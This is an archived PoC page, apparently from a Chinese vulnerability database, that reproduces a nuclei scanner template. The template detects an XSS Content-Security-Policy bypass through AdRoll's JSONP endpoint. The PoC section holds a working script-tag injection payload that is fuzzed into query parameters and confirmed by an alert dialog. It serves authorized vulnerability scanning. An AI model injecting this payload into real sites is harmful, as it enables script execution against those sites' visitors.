---
title: 'adroll-csp-bypass: Content-Security-Policy Bypass - AdRoll'
cve: ''
severity: 中危
type: ''
vendor: ''
product: AdRoll
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/adroll-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/cB9q9QT1lEthNKkbEWLO1h5M0k0U45U_xOtZ4SgE1EHwfEy0LA0hn04oGCwz1vlq51btjY0-Ng7Roq9X1TX2JOnMfMXmvushfCOm3aBn
references:
- https://s4e.io/tools/adroll-content-security-policy-bypass-scanner
- https://help.adroll.com/hc/en-us/articles/6964547103629-Pixel-Troubleshooting-CSP-Errors
- https://changes.detectify.com/en/now-testing-for-the-following-vulnerabilities-B8zS65mA
- https://4thoughtmarketing.com/wp-content/uploads/2023/07/Detectify_Coverage_July_2018.pdf
- https://nuclei-templates.com/vulnerability/dast/
- https://www.cobalt.io/blog/csp-and-bypasses
---

# adroll-csp-bypass: Content-Security-Policy Bypass - AdRoll

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cB9q9QT1lEthNKkbEWLO1h5M0k0U45U_xOtZ4SgE1EHwfEy0LA0hn04oGCwz1vlq51btjY0-Ng7Roq9X1TX2JOnMfMXmvushfCOm3aBn) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：AdRoll
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: adroll-csp-bypass

info:
  name: Content-Security-Policy Bypass - AdRoll
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,adroll,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "adroll.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: adroll_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://d.adroll.com/user_attrs?advertisable_eid=5L5IV3X4ZNCUZFMLN5KKOD&jsonp=alert(document.domain)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "adroll_csp_xss == true"
# digest: 4a0a00473045022016493e29406e1a8c4287be587d5286125d287c2957e9e8c7f092a170453fdae302210091c0bfc6435707008003306a43bb1f31dafcdcbc9dab65d2630013a5a331e25e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_adroll-csp-bypass-content-security-policy-bypass-adroll.yaml`](../../pocs/2025/2025_adroll-csp-bypass-content-security-policy-bypass-adroll.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/adroll-csp-bypass.yaml
- https://s4e.io/tools/adroll-content-security-policy-bypass-scanner
- https://help.adroll.com/hc/en-us/articles/6964547103629-Pixel-Troubleshooting-CSP-Errors
- https://changes.detectify.com/en/now-testing-for-the-following-vulnerabilities-B8zS65mA
- https://4thoughtmarketing.com/wp-content/uploads/2023/07/Detectify_Coverage_July_2018.pdf
- https://nuclei-templates.com/vulnerability/dast/
- https://www.cobalt.io/blog/csp-and-bypasses
